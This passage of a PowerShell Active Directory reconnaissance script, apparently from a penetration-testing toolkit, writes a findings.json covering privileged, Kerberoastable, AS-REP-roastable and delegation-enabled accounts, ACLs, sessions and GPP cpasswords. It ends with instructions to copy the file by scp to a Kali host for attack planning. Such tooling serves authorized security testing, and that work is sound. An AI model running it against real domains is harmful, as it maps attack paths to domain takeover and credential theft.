$isEffectiveDA = ($myEffectiveGroups | Where-Object { $_.Name -in @('Domain Admins','Enterprise Admins','Administrators','Schema Admins') }).Count -gt 0

# Top-level findings.json document
$findingsDoc = [ordered]@{
    schema_version = "1.0"
    metadata       = [ordered]@{
        domain      = $Script:Domain.Name
        forest      = $forestObj.Name
        base_dn     = $baseDN
        pdc         = $pdc
        dcs         = $dcExport
        run_as      = "$env:USERDOMAIN\$env:USERNAME"
        run_from    = $env:COMPUTERNAME
        timestamp   = (Get-Date).ToString('o')
        output_path = $OutputPath
    }
    current_user   = [ordered]@{
        username        = $env:USERNAME
        dn              = $me.DN
        sid             = $me.SID
        admin_count     = [int]$me.AdminCount
        uac_raw         = $me.UAC_Raw
        direct_groups   = $myEffectiveExport.direct_groups
        indirect_groups = $myEffectiveExport.indirect_groups
        is_da           = $isEffectiveDA
        local_admin_on  = $adminBoxes
        spn             = $me.SPN
    }
    domain_policy = $policyMap
    fsmo = [ordered]@{
        pdc_emulator          = $Script:Domain.PdcRoleOwner.Name
        rid_master            = $Script:Domain.RidRoleOwner.Name
        infrastructure_master = $Script:Domain.InfrastructureRoleOwner.Name
        schema_master         = $forestObj.SchemaRoleOwner.Name
        naming_master         = $forestObj.NamingRoleOwner.Name
    }
    users = [ordered]@{
        all                       = @($allUsersExport)
        privileged                = @($privExport)
        kerberoastable            = @($kerbExport)
        asrep_roastable           = @($asrepExport)
        passwd_notreqd            = @($passwdNotReqdExport)
        unconstrained_delegation  = @($unconstrainedUserExport)
        constrained_delegation_t2a4d = @($users | Where-Object { $_.UAC_Raw -band $UAC_FLAGS['TRUSTED_TO_AUTH_FOR_DELEGATION'] } | ForEach-Object {
            [pscustomobject]@{ username = $_.Username; enabled = $_.Enabled }
        })
    }
    computers = [ordered]@{
        all                      = @($compExport)
        dcs                      = $dcExport
        unconstrained_delegation = @($unconstrainedCompExport)
    }
    groups = [ordered]@{
        high_value     = $hvMembership
        nested_chains  = @($nestedGroups | ForEach-Object {
            $resolved = Resolve-GroupMembersRecursive $_.DN
            [pscustomobject]@{
                name        = $_.Name
                direct_count = $_.MemberCount
                chain        = $resolved
            }
        })
    }
    acl_findings = [ordered]@{
        unexpected = @($aceExport)
        total_hits = $aclHits.Count
    }
    shares          = @($sharesExport)
    sessions        = @($sessionsExport)
    gpp_cpasswords  = @($gppFindings)
    share_keyword_hits = @($kwFindings)
    findings = @($Findings)
}

$jsonPath = Join-Path $OutputPath 'findings.json'
$findingsDoc | ConvertTo-Json -Depth 10 -Compress:$false | Out-File $jsonPath -Encoding UTF8
Write-Good "findings.json written: $jsonPath"
Write-Info "  Transfer to Kali:  scp <user>@<host>:$jsonPath ."
Write-Info "  Then run:          ./adplan findings.json"

Write-Banner "DONE"
Write-Host ""
Write-Host "Output folder : " -NoNewline; Write-Host $OutputPath -ForegroundColor Cyan
Write-Host "Findings      : " -NoNewline; Write-Host "$($Findings.Count) total" -ForegroundColor Cyan
Write-Host "JSON for tools: " -NoNewline; Write-Host $jsonPath -ForegroundColor Cyan
Write-Host ""
